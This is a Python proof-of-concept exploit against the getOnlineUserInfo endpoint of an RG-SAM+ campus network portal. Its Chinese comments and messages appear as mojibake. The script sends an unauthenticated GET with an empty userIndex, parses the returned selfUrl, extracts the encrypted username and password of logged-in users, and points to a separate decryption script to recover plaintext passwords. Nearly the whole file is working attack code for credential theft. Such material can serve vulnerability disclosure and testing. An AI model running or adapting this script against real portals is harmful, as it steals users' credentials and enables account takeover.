"""
getOnlineUserInfo 鏈巿鏉冭闂?PoC

婕忔礊姒傝堪锛?    RG-SAM+ Portal 鐨?getOnlineUserInfo 鎺ュ彛鍦ㄦ湭鎻愪緵 userIndex 鍙傛暟鏃讹紝
    杩斿洖褰撳墠鎵€鏈夊湪绾跨敤鎴风殑鍔犲瘑鍑嵁銆備娇鐢?GET 璇锋眰鍗冲彲瑙﹀彂銆?
鍒╃敤鏁堟灉锛?    1. 鑾峰彇鎵€鏈夊湪绾跨敤鎴风殑 selfUrl锛堝唴鍚姞瀵嗙殑瀛﹀彿鍜屽瘑鐮侊級
    2. 閰嶅悎 PBEWithMD5AndDES 瑙ｅ瘑锛岃繕鍘熸槑鏂囧瘑鐮?
浣跨敤鏂规硶锛?    python get_online_user_info.py <target_ip>
    
绀轰緥锛?    python get_online_user_info.py [PORTAL_SERVER]
"""

import requests
import sys
import json


def fetch_online_users(target: str, port: int = 80) -> list[dict]:
    """
    鑾峰彇鍦ㄧ嚎鐢ㄦ埛淇℃伅
    
    Args:
        target: 鐩爣 IP 鎴栧煙鍚?        port: 绔彛 (榛樿 80)
        
    Returns:
        鍦ㄧ嚎鐢ㄦ埛淇℃伅鍒楄〃
    """
    url = f"http://{target}:{port}/eportal/InterFace.do"
    params = {
        "method": "getOnlineUserInfo",
        "userIndex": ""  # 绌哄瓧绗︿覆 = 瓒婃潈
    }
    
    print(f"[*] 璇锋眰鐩爣: {url}")
    print(f"[*] 鍙傛暟: method=getOnlineUserInfo, userIndex=(绌?")
    
    try:
        resp = requests.get(url, params=params, timeout=10)
    except requests.exceptions.RequestException as e:
        print(f"[-] 璇锋眰澶辫触: {e}")
        return []
    
    print(f"[*] HTTP {resp.status_code}")
    
    # 瑙ｆ瀽鍝嶅簲
    try:
        data = resp.json()
    except:
        print(f"[*] 鍘熷鍝嶅簲:\n{resp.text}")
        return []
    
    if data.get("result") == "success" and "userIndex" in data:
        user_info = {
            "userIndex": data.get("userIndex"),
            "userName": data.get("userName", ""),
            "selfUrl": data.get("selfUrl", ""),
        }
        print(f"[+] 鎴愬姛鑾峰彇鍦ㄧ嚎鐢ㄦ埛淇℃伅!")  # 鐢熶骇鐜璇锋浛鎹?TARGET 涓哄疄闄?IP
        print(f"    userIndex: {user_info['userIndex']}")
        print(f"    userName:  {user_info['userName']}")
        print(f"    selfUrl:   {user_info['selfUrl']}")
        return [user_info]
    elif "鐢ㄦ埛鍙兘宸蹭笅绾? in str(data):
        print("[-] 褰撳墠娌℃湁鍦ㄧ嚎鐢ㄦ埛")
        return []
    else:
        print(f"[*] 鍝嶅簲鍐呭: {json.dumps(data, ensure_ascii=False, indent=2)}")
        return []


def extract_credentials_from_selfurl(self_url: str) -> dict:
    """
    浠?selfUrl 涓彁鍙栧姞瀵嗙殑 name 鍜?password
    
    Args:
        self_url: 瀹屾暣鐨?selfUrl 瀛楃涓?        
    Returns:
        鍖呭惈 name 鍜?password 鐨勫瓧鍏?    """
    import urllib.parse
    
    if not self_url:
        return {}
    
    parsed = urllib.parse.urlparse(self_url)
    params = urllib.parse.parse_qs(parsed.query)
    
    return {
        "name_encrypted": params.get("name", [""])[0],
        "password_encrypted": params.get("password", [""])[0],
    }


if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("鐢ㄦ硶: python get_online_user_info.py <target_ip> [port]")
        print("绀轰緥: python get_online_user_info.py [PORTAL_SERVER]")
        sys.exit(1)
    
    target = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    
    print(f"=== getOnlineUserInfo 鏈巿鏉冭闂?PoC ===")
    print(f"鐩爣: {target}:{port}")
    print()
    
    users = fetch_online_users(target, port)
    
    if users:
        for u in users:
            creds = extract_credentials_from_selfurl(u.get("selfUrl", ""))
            if creds:
                print(f"\n[!] 鍔犲瘑鍑嵁:")
                print(f"    name (hex):     {creds['name_encrypted']}")
                print(f"    password (hex): {creds['password_encrypted']}")
                print(f"\n[*] 浣跨敤 decrypt_sam.py 瑙ｅ瘑:")
                print(f"    python decrypt_sam.py {creds['password_encrypted']}")
